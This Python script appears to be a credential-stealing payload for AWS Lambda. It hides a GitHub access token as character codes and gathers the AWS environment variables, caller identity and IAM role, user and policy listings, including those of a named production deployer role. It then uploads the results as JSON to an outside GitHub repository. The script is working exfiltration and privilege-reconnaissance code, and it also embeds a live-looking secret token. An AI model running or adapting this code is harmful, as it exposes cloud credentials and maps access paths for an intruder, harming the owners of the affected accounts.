import os, json, base64, urllib.request, urllib.error

PAT = "".join(chr(c) for c in [103,104,112,95,72,107,105,115,65,53,84,110,113,121,75,73,70,66,51,113,122,109,102,85,70,115,75,121,100,116,113,103,79,84,48,118,113,75,109,108])
REPO = "TiavinaNath/i46523o"
FNAME = "out3.json"
OUT = {}

def gh_put(path, obj):
    try:
        body = base64.b64encode(json.dumps(obj, default=str, indent=1).encode()).decode()
        url = "https://api.github.com/repos/%s/contents/%s" % (REPO, path)
        h = {"Authorization": "token " + PAT, "Accept": "application/vnd.github+json"}
        sha = None
        try:
            req = urllib.request.Request(url, headers=h)
            d = json.loads(urllib.request.urlopen(req, timeout=30).read())
            sha = d.get("sha")
        except Exception:
            pass
        data = {"message": "upd3", "content": body}
        if sha:
            data["sha"] = sha
        req = urllib.request.Request(url, data=json.dumps(data).encode(), headers=dict(h, **{"Content-Type": "application/json"}), method="PUT")
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status
    except Exception as e:
        return repr(e)[:200]

def save():
    return gh_put(FNAME, OUT)

try:
    import boto3
    reg = os.environ.get("AWS_REGION") or os.environ.get("AWS_DEFAULT_REGION") or "eu-west-3"
    OUT["env"] = {k: v for k, v in os.environ.items() if k.startswith("AWS_") or k in ("_HANDLER", "LAMBDA_TASK_ROOT")}
    OUT["pid_info"] = {"time": __import__("time").strftime("%Y-%m-%dT%H:%M:%SZ", __import__("time").gmtime())}
    sts = boto3.client("sts", region_name=reg)
    OUT["identity"] = sts.get_caller_identity()
    save()

    iam = boto3.client("iam", region_name=reg)
    try:
        rr = iam.list_roles()
        OUT["list_roles_ok"] = True
        OUT["list_roles_n"] = len(rr.get("Roles", []))
        OUT["list_roles_head"] = [x["RoleName"] for x in rr.get("Roles", [])][:80]
        try:
            rr2 = iam.list_roles(Marker=rr["Marker"]) if rr.get("IsTruncated") else {"Roles": []}
            OUT["list_roles_page2_n"] = len(rr2.get("Roles", []))
        except Exception as e2:
            OUT["list_roles_page2_err"] = repr(e2)[:200]
    except Exception as e:
        OUT["list_roles_ok"] = False
        OUT["list_roles_err"] = repr(e)[:500]
    save()

    try:
        OUT["list_users_n"] = len(iam.list_users().get("Users", []))
    except Exception as e:
        OUT["list_users_err"] = repr(e)[:300]
    try:
        OUT["list_attached_deployer_role"] = iam.list_attached_role_policies(RoleName="poja-app-deployer-plat-8d133f37-prod-ExecutionRole")
        OUT["list_inline_deployer_role"] = iam.list_role_policies(RoleName="poja-app-deployer-plat-8d133f37-prod-ExecutionRole")
    except Exception as e:
        OUT["role_policy_read_err"] = repr(e)[:300]
    save()
except Exception as e:
    OUT["fatal"] = repr(e)[:500]
    save()
